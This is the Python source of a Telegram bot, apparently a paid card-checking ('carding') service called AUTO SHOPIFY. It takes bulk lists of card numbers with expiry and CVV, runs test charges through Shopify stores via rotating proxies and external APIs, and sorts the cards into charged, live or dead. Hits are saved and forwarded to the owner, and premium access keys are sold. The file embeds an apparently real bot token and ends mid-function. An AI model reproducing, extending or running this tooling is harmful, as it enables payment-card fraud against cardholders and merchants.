#!/usr/bin/env python3
"""
AUTO SHOPIFY v4 — owner-managed global sites & proxies.
Users just /chk.
"""
import asyncio
import io
import os
import re
import secrets
import time
from collections import deque
from datetime import datetime, timedelta, timezone
from typing import Optional

import aiosqlite
import httpx
from telegram import Update, InlineKeyboardButton, InlineKeyboardMarkup
from telegram.constants import ParseMode
from telegram.ext import (
    Application, CommandHandler, CallbackQueryHandler,
    ContextTypes,
)

# ─────────────── config ───────────────
BOT_TOKEN = os.environ.get("BOT_TOKEN", "9088285296:AAGO521xm-NSbo9DmYVzAoYfdWitF5ah4Ps")
OWNER_ID = int(os.environ.get("OWNER_ID", "6566026385"))
BOT_USERNAME = os.environ.get("BOT_USERNAME", "@zyeleoShopiBOT")
BOT_NAME = os.environ.get("BOT_NAME", "ULTRA SHOPIFY")
DEV_NAME = os.environ.get("DEV_NAME", "ZYELEO")
OWNER_LINK = os.environ.get("OWNER_LINK", "https://t.me/zyeleo")
DB_PATH = os.environ.get("DB_PATH", "gateway.db")

BATCH_CONCURRENCY = int(os.environ.get("BATCH_CONCURRENCY", "12"))
REQ_TIMEOUT = float(os.environ.get("REQ_TIMEOUT", "90"))
PROXY_PROBE_TIMEOUT = 6.0
RATE_SEC = 1.5

IST = timezone(timedelta(hours=5, minutes=30))

APIS = [
    "https://shopify-api-b6yt.onrender.com", "https://shopiv2.onrender.com",
    "https://shopiv3.onrender.com", "https://shpiapi.onrender.com",
    "https://shpiapi-1.onrender.com", "https://shpiapi-2.onrender.com",
    "https://shpiapi-3.onrender.com", "https://shpiapi-4.onrender.com",
    "https://shpiapi-5.onrender.com", "https://shpiapi-6.onrender.com",
    "https://shpiapi-7.onrender.com", "https://shpiapi-8.onrender.com",
    "https://shpiapi-9.onrender.com", "https://shpiapi-10.onrender.com",
    "https://shpiapi-11.onrender.com", "https://shpiapi-12.onrender.com",
    "https://shpiapi-13.onrender.com", "https://shpiapi-14.onrender.com",
    "https://shpiapi-15.onrender.com", "https://shpiapi-16.onrender.com",
    "https://shpiapi-17.onrender.com", "https://shpiapi-18.onrender.com",
    "https://shpiapi-19.onrender.com", "https://shpiapi-20.onrender.com",
    "https://shpiapi-21.onrender.com", "https://shpiapi-22.onrender.com",
    "https://shpiapi-23.onrender.com", "https://shpiapi10.onrender.com",
    "https://shpiapi11.onrender.com", "https://shpiapi12.onrender.com",
    "https://shpiapi13.onrender.com", "https://shpiapi9.onrender.com",
    "https://shpiapi8.onrender.com", "https://shpiapi7.onrender.com",
    "https://shpiapi6.onrender.com", "https://shpiapi5.onrender.com",
    "https://shpiapi4.onrender.com", "https://shpiapi3.onrender.com",
]

_pool = deque(APIS)
_pool_lock = asyncio.Lock()
_client: Optional[httpx.AsyncClient] = None


def _client_get() -> httpx.AsyncClient:
    global _client
    if _client is None or _client.is_closed:
        _client = httpx.AsyncClient(
            timeout=httpx.Timeout(REQ_TIMEOUT, connect=10.0),
            limits=httpx.Limits(max_connections=300, max_keepalive_connections=150),
        )
    return _client


async def _pick() -> str:
    async with _pool_lock:
        api = _pool[0]
        _pool.rotate(-1)
        return api


async def _call(path: str, payload: dict) -> dict:
    for _ in range(len(APIS)):
        api = await _pick()
        try:
            c = _client_get()
            r = await c.post(f"{api}{path}", json=payload)
            if r.status_code in (200, 400):
                try:
                    return r.json()
                except Exception:
                    return {"Response": "ERROR", "error": "bad-json"}
        except Exception:
            continue
    return {"Response": "ERROR", "error": "all hosts failed"}


# ─────────────── DB ───────────────
async def db_init():
    async with aiosqlite.connect(DB_PATH) as db:
        await db.executescript("""
            CREATE TABLE IF NOT EXISTS users (
                user_id INTEGER PRIMARY KEY, username TEXT,
                plan TEXT DEFAULT 'free', plan_expires INTEGER DEFAULT 0,
                first_seen INTEGER, last_seen INTEGER
            );
            CREATE TABLE IF NOT EXISTS keys (
                key TEXT PRIMARY KEY, plan TEXT, duration_days INTEGER,
                max_devices INTEGER DEFAULT 1, created_by INTEGER, created_at INTEGER,
                redeemed_by INTEGER DEFAULT 0, redeemed_at INTEGER DEFAULT 0,
                redeemed_count INTEGER DEFAULT 0, revoked INTEGER DEFAULT 0
            );
            CREATE TABLE IF NOT EXISTS hits (
                id INTEGER PRIMARY KEY AUTOINCREMENT,
                user_id INTEGER, site TEXT, cc TEXT,
                response TEXT, currency TEXT, price TEXT,
                gateway TEXT, created_at INTEGER
            );
            CREATE TABLE IF NOT EXISTS stats (
                user_id INTEGER PRIMARY KEY,
                checked INTEGER DEFAULT 0, charged INTEGER DEFAULT 0,
                live INTEGER DEFAULT 0, dead INTEGER DEFAULT 0,
                errors INTEGER DEFAULT 0, api_errors INTEGER DEFAULT 0
            );
            CREATE TABLE IF NOT EXISTS global_sites (site TEXT PRIMARY KEY);
            CREATE TABLE IF NOT EXISTS global_proxies (proxy TEXT PRIMARY KEY);
        """)
        await db.commit()


async def db_user_get(uid):
    async with aiosqlite.connect(DB_PATH) as db:
        db.row_factory = aiosqlite.Row
        async with db.execute("SELECT * FROM users WHERE user_id=?", (uid,)) as cur:
            row = await cur.fetchone()
            return dict(row) if row else None


async def db_user_ensure(uid, username):
    now = int(time.time())
    async with aiosqlite.connect(DB_PATH) as db:
        await db.execute(
            "INSERT INTO users (user_id, username, first_seen, last_seen) VALUES (?,?,?,?) "
            "ON CONFLICT(user_id) DO UPDATE SET username=excluded.username, last_seen=excluded.last_seen",
            (uid, username or "", now, now))
        await db.execute("INSERT OR IGNORE INTO stats (user_id) VALUES (?)", (uid,))
        await db.commit()


async def db_plan(uid):
    u = await db_user_get(uid)
    if not u:
        return "free", 0
    plan = u.get("plan") or "free"
    exp = u.get("plan_expires") or 0
    if plan != "free" and exp and exp < int(time.time()):
        async with aiosqlite.connect(DB_PATH) as db:
            await db.execute("UPDATE users SET plan='free', plan_expires=0 WHERE user_id=?", (uid,))
            await db.commit()
        return "free", 0
    return plan, exp


async def db_stats_bump(uid, kind):
    col = {"checked": "checked", "charged": "charged", "live": "live",
           "dead": "dead", "errors": "errors", "api_errors": "api_errors"}.get(kind)
    if not col:
        return
    async with aiosqlite.connect(DB_PATH) as db:
        await db.execute(f"UPDATE stats SET {col}={col}+1 WHERE user_id=?", (uid,))
        await db.commit()


async def db_stats_get(uid):
    async with aiosqlite.connect(DB_PATH) as db:
        db.row_factory = aiosqlite.Row
        async with db.execute("SELECT * FROM stats WHERE user_id=?", (uid,)) as cur:
            row = await cur.fetchone()
            return dict(row) if row else {"checked": 0, "charged": 0, "live": 0,
                                          "dead": 0, "errors": 0, "api_errors": 0}


async def db_hit_save(uid, site, row):
    async with aiosqlite.connect(DB_PATH) as db:
        await db.execute(
            "INSERT INTO hits (user_id, site, cc, response, currency, price, gateway, created_at) "
            "VALUES (?,?,?,?,?,?,?,?)",
            (uid, site, row.get("CC", ""), row.get("Response", ""),
             row.get("Currency", ""), row.get("Price", ""), row.get("Gateway", ""),
             int(time.time())))
        await db.commit()


async def db_key_redeem(uid, key):
    async with aiosqlite.connect(DB_PATH) as db:
        db.row_factory = aiosqlite.Row
        async with db.execute("SELECT * FROM keys WHERE key=?", (key,)) as cur:
            krow = await cur.fetchone()
        if not krow:
            return False, "invalid key"
        k = dict(krow)
        if k["revoked"]:
            return False, "key revoked"
        if k["redeemed_by"] and k["redeemed_by"] != uid:
            return False, "used by someone else"
        now = int(time.time())
        duration = (k["duration_days"] or 30) * 86400
        u = await db_user_get(uid)
        base = max(now, (u or {}).get("plan_expires") or 0)
        new_exp = base + duration
        await db.execute("UPDATE users SET plan='premium', plan_expires=? WHERE user_id=?",
                         (new_exp, uid))
        await db.execute(
            "UPDATE keys SET redeemed_by=?, redeemed_at=?, redeemed_count=redeemed_count+1 WHERE key=?",
            (uid, now, key))
        await db.commit()
    days = (new_exp - now) // 86400
    return True, f"premium active, {days} days"


async def db_key_create(plan, days, max_dev, qty, created_by):
    keys = []
    async with aiosqlite.connect(DB_PATH) as db:
        for _ in range(qty):
            key = f"MULTI-{secrets.token_hex(3).upper()}-{days}D-{max_dev}U"
            keys.append(key)
            await db.execute(
                "INSERT INTO keys (key, plan, duration_days, max_devices, created_by, created_at) "
                "VALUES (?,?,?,?,?,?)",
                (key, plan, days, max_dev, created_by, int(time.time())))
        await db.commit()
    return keys


async def db_all_user_ids():
    async with aiosqlite.connect(DB_PATH) as db:
        async with db.execute("SELECT user_id FROM users") as cur:
            return [r[0] for r in await cur.fetchall()]


# ─────────────── GLOBAL sites / proxies ───────────────
async def g_sites() -> list[str]:
    async with aiosqlite.connect(DB_PATH) as db:
        async with db.execute("SELECT site FROM global_sites") as cur:
            return [r[0] for r in await cur.fetchall()]


async def g_site_add(site: str) -> bool:
    async with aiosqlite.connect(DB_PATH) as db:
        try:
            await db.execute("INSERT INTO global_sites (site) VALUES (?)", (site,))
            await db.commit()
            return True
        except aiosqlite.IntegrityError:
            return False


async def g_sites_clear():
    async with aiosqlite.connect(DB_PATH) as db:
        await db.execute("DELETE FROM global_sites")
        await db.commit()


async def g_proxies() -> list[str]:
    async with aiosqlite.connect(DB_PATH) as db:
        async with db.execute("SELECT proxy FROM global_proxies") as cur:
            return [r[0] for r in await cur.fetchall()]


async def g_proxy_add(p: str) -> bool:
    async with aiosqlite.connect(DB_PATH) as db:
        try:
            await db.execute("INSERT INTO global_proxies (proxy) VALUES (?)", (p,))
            await db.commit()
            return True
        except aiosqlite.IntegrityError:
            return False


async def g_proxies_clear():
    async with aiosqlite.connect(DB_PATH) as db:
        await db.execute("DELETE FROM global_proxies")
        await db.commit()


# ─────────────── helpers ───────────────
CARD_RE = re.compile(r"^\d{13,19}\s*[|:\s/]\s*\d{1,2}\s*[|:\s/]\s*\d{2,4}\s*[|:\s/]\s*\d{3,4}$")
_last_req = {}
running = {}


def _rate_ok(uid):
    now = time.time()
    if now - _last_req.get(uid, 0) < RATE_SEC:
        return False
    _last_req[uid] = now
    return True


def _now_ist():
    return datetime.now(IST).strftime("%I:%M:%S %p IST")


def _plan_badge(plan):
    return {"premium": "💎 Premium", "admin": "👑 Admin"}.get(plan, "🆓 Free")


def _is_owner(uid):
    return OWNER_ID and uid == OWNER_ID


def _normalize_card(c):
    c = c.strip()
    if not CARD_RE.match(c):
        return None
    parts = re.split(r"[|:\s/]+", c)
    if len(parts) < 4:
        return None
    return "|".join(parts[:4])


def _classify(row):
    r = (row.get("Response") or "").upper()
    if r in ("ORDER_PAID", "PAYMENT_SUCCESSFUL", "CHARGED", "SUBMIT_SUCCESS"):
        return "charged"
    if r in ("INSUFFICIENT_FUNDS", "3DS_REQUIRED", "APPROVED", "LIVE"):
        return "live"
    if r == "ERROR":
        return "error"
    if "API" in r or "ALL_HOSTS" in r:
        return "api_error"
    return "dead"


def _norm_proxy(p):
    p = p.strip()
    if not p or " " in p:
        return None
    m = re.match(r"^(https?|socks4|socks5)://", p, re.IGNORECASE)
    if m:
        scheme = m.group(1).lower()
        rest = p[len(m.group(0)):]
        if "@" in rest:
            creds, hp = rest.rsplit("@", 1)
            if ":" not in hp:
                return None
            return f"{scheme}://{creds}@{hp}"
        if ":" not in rest:
            return None
        return f"{scheme}://{rest}"
    if "@" in p:
        creds, hp = p.rsplit("@", 1)
        if hp.count(":") != 1:
            return None
        return f"http://{creds}@{hp}"
    if p.count(":") == 1:
        return f"http://{p}"
    return None


def _site_norm(s):
    s = s.strip()
    if not s or " " in s:
        return ""
    if not s.startswith(("http://", "https://")):
        s = "https://" + s
    return s.rstrip("/")


async def _proxy_alive(proxy, timeout=PROXY_PROBE_TIMEOUT):
    try:
        c = _client_get()
        r = await c.get("https://api.ipify.org?format=json", proxy=proxy, timeout=timeout)
        return r.status_code == 200
    except Exception:
        return False


def _bin_info(cc):
    num = re.sub(r"\D", "", cc.split("|")[0])
    if not num:
        return "UNKNOWN"
    if num[0] == "4":
        brand = "VISA"
    elif num[:2] in ("51","52","53","54","55") or (len(num) >= 4 and 2221 <= int(num[:4]) <= 2720):
        brand = "MASTERCARD"
    elif num[:2] in ("34","37"):
        brand = "AMEX"
    elif num[:4] == "6011":
        brand = "DISCOVER"
    elif num[:4] in ("3528","3529"):
        brand = "JCB"
    else:
        brand = "UNKNOWN"
    return f"{brand} - {num[:6]}"


# ─────────────── messages ───────────────
def _hit_msg(row, uid, mention, kind):
    icon = "❆" if kind == "charged" else "🔥"
    label = "Charged 💎" if kind == "charged" else "Live 🔥"
    cc = row.get("CC", "?")
    price = row.get("Price", "?")
    cur = row.get("Currency", "")
    gw = row.get("Gateway", "shopify_payments")
    resp = row.get("Response", "?")
    return (
        f"[{icon}] {label}\n\n"
        f"👤 {mention} | ID: `{uid}`\n\n"
        f"💳\n   ⤷ `{cc}`\n"
        f"Gate ➳ {gw} {price} {cur}\n"
        f"──────────\n\n"
        f"Resp ➳ {resp}\n"
        f"Bin ➳ {_bin_info(cc)} 🇺🇸\n"
        f"──────────\n"
        f"⏱ ➳ {_now_ist()}\n"
        f"🔗 ➳ {mention} [{_plan_badge('premium')}]\n"
        f"🤩 ➳ {BOT_NAME}"
    )


def _results_msg(stats, gateway, price, cur, elapsed_s, charged_ccs, live_ccs):
    h, rem = divmod(elapsed_s, 3600)
    m, s = divmod(rem, 60)
    elapsed_str = f"{h}h {m}m {s}s"
    hits_lines = [f"✅ {c}" for c in charged_ccs] + [f"🔥 {c}" for c in live_ccs]
    hits_block = "\n".join(hits_lines) if hits_lines else "—"
    return (
        f"⚡💳 ㅤ𝘼𝙪𝙩𝙤 𝙎𝙝𝙤𝙥𝙞𝙛𝙮 💳⚡\n"
        f"━━━━━━━━━━━━━━━━━\n"
        f"⚡💠 𝐑𝐞𝐬𝐮𝐥𝐭𝐬\n"
        f"💳 Total: {stats['checked']} | ✅ Charged: {stats['charged']} | "
        f"🔥 Live: {stats['live']} | ❌ Dead: {stats['dead']} | "
        f"⚠️ Error: {stats['errors']} | ⚠️ API Error: {stats['api_errors']}\n"
        f"🌐 𝗚𝗮𝘁𝙚𝙬𝙖𝙮 ⇾ 🔥 {gateway} | 💰 {price} {cur}\n"
        f"⏱️ Time: {elapsed_str}\n"
        f"━━━━━━━━━━━━━━━━━\n"
        f"🎯💠 𝐇𝐢𝐭𝐬\n"
        f"{hits_block}\n\n"
        f"━━━━━━━━━━━━━━━━━\n\n"
        f"🤖 Bot By: {DEV_NAME}"
    )


# ─────────────── core ───────────────
async def _check_one(card, sites, proxies):
    for site in sites:
        payload = {"cc": card, "site": site, "min_price": 0.5, "max_price": 0.0}
        if proxies:
            payload["proxy_urls"] = ",".join(proxies)
            payload["proxy"] = proxies[0]
        row = await _call("/shopii", payload)
        if row.get("Response") != "ERROR":
            row["_site"] = site
            return row
    return {"Response": "ERROR", "CC": card, "error": "all sites failed"}


# ─────────────── /chk ───────────────
async def cmd_chk(update: Update, ctx: ContextTypes.DEFAULT_TYPE):
    uid = update.effective_user.id
    await db_user_ensure(uid, update.effective_user.username or update.effective_user.first_name)
    plan, _ = await db_plan(uid)
    if plan == "free" and not _is_owner(uid):
        return await update.message.reply_text("🔒 premium only. /buy or /redeem")

    if running.get(uid):
        return await update.message.reply_text("already running. /stop first")
    if not _rate_ok(uid):
        return await update.message.reply_text("⏳ slow down")

    cards = []
    if update.message.reply_to_message:
        rm = update.message.reply_to_message
        if rm.document:
            if not rm.document.file_name.lower().endswith(".txt"):
                return await update.message.reply_text("need a .txt file")
            f = await ctx.bot.get_file(rm.document.file_id)
            data = await f.download_as_bytearray()
            cards = [ln.strip() for ln in bytes(data).decode("utf-8", errors="ignore").splitlines() if ln.strip()]
        elif rm.text:
            cards = [ln.strip() for ln in rm.text.splitlines() if ln.strip()]
        else:
            return await update.message.reply_text("reply to .txt or text with cards")
    elif ctx.args:
        cards = [" ".join(ctx.args).strip()]
    else:
        return await update.message.reply_text(
            "usage:\n• `/chk cc|mm|yy|cvv`\n• reply to `.txt` with `/chk`",
            parse_mode=ParseMode.MARKDOWN)

    valid = [n for n in (_normalize_card(c) for c in cards) if n]
    if not valid:
        return await update.message.reply_text("❌ no valid cards")
    if len(valid) > 20000:
        return await update.message.reply_text("❌ max 20000 cards per run")

    sites = await g_sites()
    if not sites:
        return await update.message.reply_text("⚠️ owner hasn't added sites yet. try later.")

    proxies = await g_proxies()
    live_proxies = proxies
    if proxies:
        probe_msg = await update.message.reply_text(f"🔍 probing {len(proxies)} proxies…")
        async def probe(p):
            return (p, await _proxy_alive(p))
        res = await asyncio.gather(*[probe(p) for p in proxies])
        live_proxies = [p for p, ok in res if ok]
        dead = len(res) - len(live_proxies)
        try:
            await probe_msg.edit_text(f"✅ live `{len(live_proxies)}` · ❌ dead `{dead}`", parse_mode=ParseMode.MARKDOWN)
        except Exception:
            pass
        if not live_proxies:
            live_proxies = []

    running[uid] = True
    mention = f"@{update.effective_user.username}" if update.effective_user.username else update.effective_user.first_name
    t0 = time.time()
    counters = {"checked": 0, "charged": 0, "live": 0, "dead": 0, "errors": 0, "api_errors": 0}
    charged_ccs = []
    live_ccs = []
    sem = asyncio.Semaphore(BATCH_CONCURRENCY)
    lock = asyncio.Lock()
    meta = {"gateway": "Shopify Payments", "price": "?", "cur": "USD"}

    async def run_one(card):
        if not running.get(uid):
            return
        async with sem:
            if not running.get(uid):
                return
            try:
                row = await _check_one(card, sites, live_proxies)
            except Exception as e:
                row = {"Response": "ERROR", "CC": card, "error": str(e)[:80]}
            kind = _classify(row)
            async with lock:
                counters["checked"] += 1
                if kind == "charged":
                    counters["charged"] += 1
                    charged_ccs.append(card)
                elif kind == "live":
                    counters["live"] += 1
                    live_ccs.append(card)
                elif kind == "error":
                    counters["errors"] += 1
                elif kind == "api_error":
                    counters["api_errors"] += 1
                else:
                    counters["dead"] += 1
                if row.get("Gateway"):
                    meta["gateway"] = row["Gateway"]
                if row.get("Price"):
                    meta["price"] = row["Price"]
                if row.get("Currency"):
                    meta["cur"] = row["Currency"]

            await db_stats_bump(uid, "checked")
            stat_key = {"charged": "charged", "live": "live", "dead": "dead",
                        "error": "errors", "api_error": "api_errors"}.get(kind, "dead")
            await db_stats_bump(uid, stat_key)

            if kind in ("charged", "live"):
                await db_hit_save(uid, row.get("_site", sites[0]), row)
                txt = _hit_msg(row, uid, mention, kind)
                try:
                    await ctx.bot.send_message(update.effective_chat.id, txt, parse_mode=ParseMode.MARKDOWN)
                except Exception:
                    pass
                if OWNER_ID and OWNER_ID != uid:
                    try:
                        await ctx.bot.send_message(OWNER_ID, txt, parse_mode=ParseMode.MARKDOWN)
                    except Exception:
                        pass

    await asyncio.gather(*[run_one(c) for c in valid])
    running[uid] = False

    elapsed = int(time.time() - t0)
    file_buf = io.BytesIO()
    header = (
        f"# AUTO SHOPIFY — {datetime.now(IST).strftime('%Y-%m-%d %H:%M:%S IST')}\n"
        f"# User: {mention} (id={uid})\n"
        f"# Total: {counters['checked']} | Charged: {counters['charged']} | "
        f"Live: {counters['live']} | Dead: {counters['dead']} | "
        f"Error: {counters['errors']} | API Error: {counters['api_errors']}\n"
        f"# Gateway: {meta['gateway']} | Price: {meta['price']} {meta['cur']}\n\n"
    )
    file_buf.write(header.encode())
    if charged_ccs:
        file_buf.write(b"## CHARGED\n")
        for c in charged_ccs:
            file_buf.write(f"{c}\n".encode())
        file_buf.write(b"\n")
    if live_ccs:
        file_buf.write(b"## LIVE\n")
        for c in live_ccs:
            file_buf.write(f"{c}\n".encode())
        file_buf.write(b"\n")
    file_buf.seek(0)

    summary = _results_msg(counters, meta["gateway"], meta["price"], meta["cur"],
                           elapsed, charged_ccs, live_ccs)
    await update.effective_chat.send_message(summary)

    fname = f"hits_{uid}_{int(time.time())}.txt"
    await update.effective_chat.send_document(
        document=file_buf, filename=fname,
        caption=f"📁 {counters['charged']} charged · {counters['live']} live")


async def cmd_stop(update: Update, ctx: ContextTypes.DEFAULT_TYPE):
    uid = update.effective_user.id
    running[uid] = False
    await update.message.reply_text("🛑 stopping…")


# ─────────────── user commands ───────────────
async def cmd_start(update: Update, ctx: ContextTypes.DEFAULT_TYPE):
    uid = update.effective_user.id
    await db_user_ensure(uid, update.effective_user.username or update.effective_user.first_name)
    plan, exp = await db_plan(uid)
    exp_s = datetime.fromtimestamp(exp, IST).strftime("%d %b %Y") if exp else "—"
    s = await db_stats_get(uid)
    text = (
        f"⚡💳 *{BOT_NAME}* 💳⚡\n\n"
        f"👤 Plan: {_plan_badge('admin' if _is_owner(uid) else plan)}\n"
        f"📅 Expires: `{exp_s}`\n\n"
        f"📊 *Stats:*\n"
        f"• Checked `{s['checked']}` · Charged `{s['charged']}`\n"
        f"• Live `{s['live']}` · Dead `{s['dead']}`\n"
        f"• Errors `{s['errors']}` · API Errors `{s['api_errors']}`\n\n"
        f"*Commands:*\n"
        f"`/chk cc|mm|yy|cvv` — single\n"
        f"`/chk` reply to .txt — bulk\n"
        f"`/stats` `/redeem` `/buy` `/stop`\n"
    )
    kb = InlineKeyboardMarkup([
        [InlineKeyboardButton("💎 Buy Premium", callback_data="buy"),
         InlineKeyboardButton("📊 Stats", callback_data="stats")],
        [InlineKeyboardButton("👑 Owner", url=OWNER_LINK)],
    ])
    await update.message.reply_text(text, parse_mode=ParseMode.MARKDOWN, reply_markup=kb)


async def cmd_stats(update: Update, ctx: ContextTypes.DEFAULT_TYPE):
    uid = update.effective_user.id
    await db_user_ensure(uid, update.effective_user.username or "")
    s = await db_stats_get(uid)
    plan, exp = await db_plan(uid)
    exp_s = datetime.fromtimestamp(exp, IST).strftime("%d %b %Y") if exp else "—"
    text = (
        f"📊 *Your Stats*\n\n"
        f"👤 Plan: {_plan_badge('admin' if _is_owner(uid) else plan)}\n"
        f"📅 Expires: `{exp_s}`\n\n"
        f"🔢 Checked: `{s['checked']}`\n"
        f"💎 Charged: `{s['charged']}`\n"
        f"🔥 Live: `{s['live']}`\n"
        f"❌ Dead: `{s['dead']}`\n"
        f"⚠️ Errors: `{s['errors']}`\n"
        f"⚠️ API Errors: `{s['api_errors']}`\n"
    )
    await update.message.reply_text(text, parse_mode=ParseMode.MARKDOWN)


async def cmd_redeem(update: Update, ctx: ContextTypes.DEFAULT_TYPE):
    if not ctx.args:
        return await update.message.reply_text("usage: `/redeem KEY`", parse_mode=ParseMode.MARKDOWN)
    uid = update.effective_user.id
    await db_user_ensure(uid, update.effective_user.username or "")
    ok, msg = await db_key_redeem(uid, ctx.args[0].strip())
    if not ok:
        return await update.message.reply_text(f"❌ {msg}")
    await update.message.reply_text(f"✅ {msg}")


async def cmd_buy(update: Update, ctx: ContextTypes.DEFAULT_TYPE):
    await update.message.reply_text(
        f"💎 *Premium Access*\n\nContact owner:\n👑 {OWNER_LINK}\n\nThen `/redeem KEY`",
        parse_mode=ParseMode.MARKDOWN, disable_web_page_preview=True)


# ─────────────── owner commands ───────────────
def _owner_only(fn):
    async def wrapper(update: Update, ctx: ContextTypes.DEFAULT_TYPE):
        if not _is_owner(update.effective_user.id):
            return await update.message.reply_text("🔒 owner only")
        return await fn(update, ctx)
    return wrapper


@_owner_only
async def cmd_addsites(update: Update, ctx: ContextTypes.DEFAULT_TYPE):
    raw = []
    if update.message.reply_to_message and update.message.reply_to_message.document:
        doc = update.message.reply_to_message.document
        if not doc.file_name.lower().endswith(".txt"):
            return await update.message.reply_text("need a .txt")
        f = await ctx.bot.get_file(doc.file_id)
        data = await f.download_as_bytearray()
        raw = bytes(data).decode("utf-8", errors="ignore").splitlines()
    elif update.message.reply_to_message and update.message.reply_to_message.text:
        raw = update.message.reply_to_message.text.splitlines()
    elif ctx.args:
        raw = [" ".join(ctx.args)]
    else:
        return await update.message.reply_text(
            "usage:\n• `/addsites domain.com`\n• reply to `.txt` with `/addsites`",
            parse_mode=ParseMode.MARKDOWN)
    added = dup = bad = 0
    for ln in raw:
        s = _site_norm(ln)
        if not s or "." not in s:
            bad += 1
            continue
        if await g_site_add(s):
            added += 1
        else:
            dup += 1
    lst = await g_sites()
    await update.message.reply_text(
        f"✅ added `{added}` · dup `{dup}` · bad `{bad}`\n🌐 global sites: `{len(lst)}`",
        parse_mode=ParseMode.MARKDOWN)


@_owner_only
async def cmd_mysites(update: Update, ctx: ContextTypes.DEFAULT_TYPE):
    lst = await g_sites()
    if not lst:
        return await update.message.reply_text("no global sites yet")
    body = "\n".join(f"`{i+1}.` `{s}`" for i, s in enumerate(lst[:100]))
    more = f"\n… `{len(lst)-100}` more" if len(lst) > 100 else ""
    await update.message.reply_text(f"🌐 *Global sites ({len(lst)}):*\n{body}{more}", parse_mode=ParseMode.MARKDOWN)


@_owner_only
async def cmd_clearsites(update: Update, ctx: ContextTypes.DEFAULT_TYPE):
    await g_sites_clear()
    await update.message.reply_text("🗑 global sites cleared")


@_owner_only
async def cmd_addpxy(update: Update, ctx: ContextTypes.DEFAULT_TYPE):
    raw = []
    if update.message.reply_to_message and update.message.reply_to_message.document:
        doc = update.message.reply_to_message.document
        if not doc.file_name.lower().endswith(".txt"):
            return await update.message.reply_text("need a .txt")
        f = await ctx.bot.get_file(doc.file_id)
        data = await f.download_as_bytearray()
        raw = bytes(data).decode("utf-8", errors="ignore").splitlines()
    elif update.message.reply_to_message and update.message.reply_to_message.text:
        raw = update.message.reply_to_message.text.splitlines()
    elif ctx.args:
        raw = [" ".join(ctx.args)]
    else:
        return await update.message.reply_text(
            "usage:\n"
            "• `/addpxy host:port`\n"
            "• `/addpxy user:pass@host:port`\n"
            "• `/addpxy socks5://host:port`\n"
            "• reply to `.txt` with `/addpxy`",
            parse_mode=ParseMode.MARKDOWN)
    valid_raw, bad = [], 0
    for ln in raw:
        p = _norm_proxy(ln)
        if p:
            valid_raw.append(p)
        elif ln.strip():
            bad += 1
    if not valid_raw:
        return await update.message.reply_text(f"❌ no valid proxies (bad `{bad}`)", parse_mode=ParseMode.MARKDOWN)
    await update.message.reply_text(f"🔍 probing `{len(valid_raw)}` proxies…", parse_mode=ParseMode.MARKDOWN)
    async def probe(p):
        return (p, await _proxy_alive(p))
    res = await asyncio.gather(*[probe(p) for p in valid_raw])
    live = [p for p, ok in res if ok]
    dead = len(res) - len(live)
    added = dup = 0
    for p in live:
        if await g_proxy_add(p):
            added += 1
        else:
            dup += 1
    total = await g_proxies()
    await update.message.reply_text(
        f"📊 *Proxy add result*\n\n"
        f"✅ live `{len(live)}` · ❌ dead `{dead}` · ➖ bad `{bad}`\n"
        f"📥 added `{added}` · dup `{dup}`\n"
        f"🌐 global proxies: `{len(total)}`",
        parse_mode=ParseMode.MARKDOWN)


@_owner_only
async def cmd_myproxy(update: Update, ctx: ContextTypes.DEFAULT_TYPE):
    lst = await g_proxies()
    if not lst:
        return await update.message.reply_text("no global proxies")
    body = "\n".join(f"`{i+1}.` `{p}`" for i, p in enumerate(lst[:100]))
    more = f"\n… `{len(lst)-100}` more" if len(lst) > 100 else ""
    await update.message.reply_text(f"🌐 *Global proxies ({len(lst)}):*\n{body}{more}", parse_mode=ParseMode.MARKDOWN)


@_owner_only
async def cmd_clearpxy(update: Update, ctx: ContextTypes.DEFAULT_TYPE):
    await g_proxies_clear()
    await update.message.reply_text("🗑 global proxies cleared")


@_owner_only
async def cmd_admin(update: Update, ctx: ContextTypes.DEFAULT_TYPE):
    nsites = len(await g_sites())
    nproxies = len(await g_proxies())
    text = (
        f"👑 *Admin*\n\n"
        f"🌐 global sites: `{nsites}`\n"
        f"🌐 global proxies: `{nproxies}`\n\n"
        f"*Sites:*\n"
        f"`/addsites domain.com` or reply .txt\n"
        f"`/mysites` `/clearsites`\n\n"
        f"*Proxies:*\n"
        f"`/addpxy host:port` or reply .txt\n"
        f"`/myproxy` `/clearpxy`\n\n"
        f"*Users:*\n"
        f"`/genkey premium <days> <qty> <max_dev>`\n"
        f"`/giveplan <uid> <days>`\n"
        f"`/userinfo <uid>`\n"
        f"`/revoke KEY`\n"
        f"`/broadcast <text>`\n"
    )
    await update.message.reply_text(text, parse_mode=ParseMode.MARKDOWN)


@_owner_only
async def cmd_genkey(update: Update, ctx: ContextTypes.DEFAULT_TYPE):
    if len(ctx.args) < 4:
        return await update.message.reply_text(
            "usage: `/genkey premium 50 5 1`", parse_mode=ParseMode.MARKDOWN)
    try:
        plan, days, qty, max_dev = ctx.args[0].lower(), int(ctx.args[1]), int(ctx.args[2]), int(ctx.args[3])
    except ValueError:
        return await update.message.reply_text("❌ bad numbers")
    if plan != "premium" or qty < 1 or qty > 50:
        return await update.message.reply_text("plan=premium, qty 1-50")
    keys = await db_key_create(plan, days, max_dev, qty, update.effective_user.id)
    key_lines = "\n".join(f"{i+1}. `{k}`" for i, k in enumerate(keys))
    text = (
        f"📢 OFFICIAL BROADCAST 📢\n"
        f"━━━━━━━━━━━━━━━━━━━━━━━━━━\n\n"
        f"*🔑 MULTI-DEVICE KEYS GENERATED ✅*\n"
        f"━━━━━━━━━━━━━━━━━\n"
        f"👑 *Plan:* {plan.title()} Access\n"
        f"📅 *Duration:* {days} Days\n"
        f"👥 *Max Users Per Key:* {max_dev}\n"
        f"📊 *Quantity:* {qty}\n"
        f"━━━━━━━━━━━━━━━━━\n{key_lines}\n━━━━━━━━━━━━━━━━━\n"
        f"💡 *Redeem:* `/redeem KEY`\n"
        f"🤖 *Bot:* @{BOT_USERNAME}\n\n"
        f"━━━━━━━━━━━━━━━━━━━━━━━━━━\n"
        f"🤖 Bot: @{BOT_USERNAME}\n"
        f"👑 Admin: [Click here]({OWNER_LINK})\n"
        f"━━━━━━━━━━━━━━━━━━━━━━━━━━"
    )
    await update.message.reply_text(text, parse_mode=ParseMode.MARKDOWN, disable_web_page_preview=True)


@_owner_only
async def cmd_broadcast(update: Update, ctx: ContextTypes.DEFAULT_TYPE):
    if not ctx.args:
        return await update.message.reply_text("usage: `/broadcast <text>`", parse_mode=ParseMode.MARKDOWN)
    text = " ".join(ctx.args)
    uids = await db_all_user_ids()
    sent = failed = 0
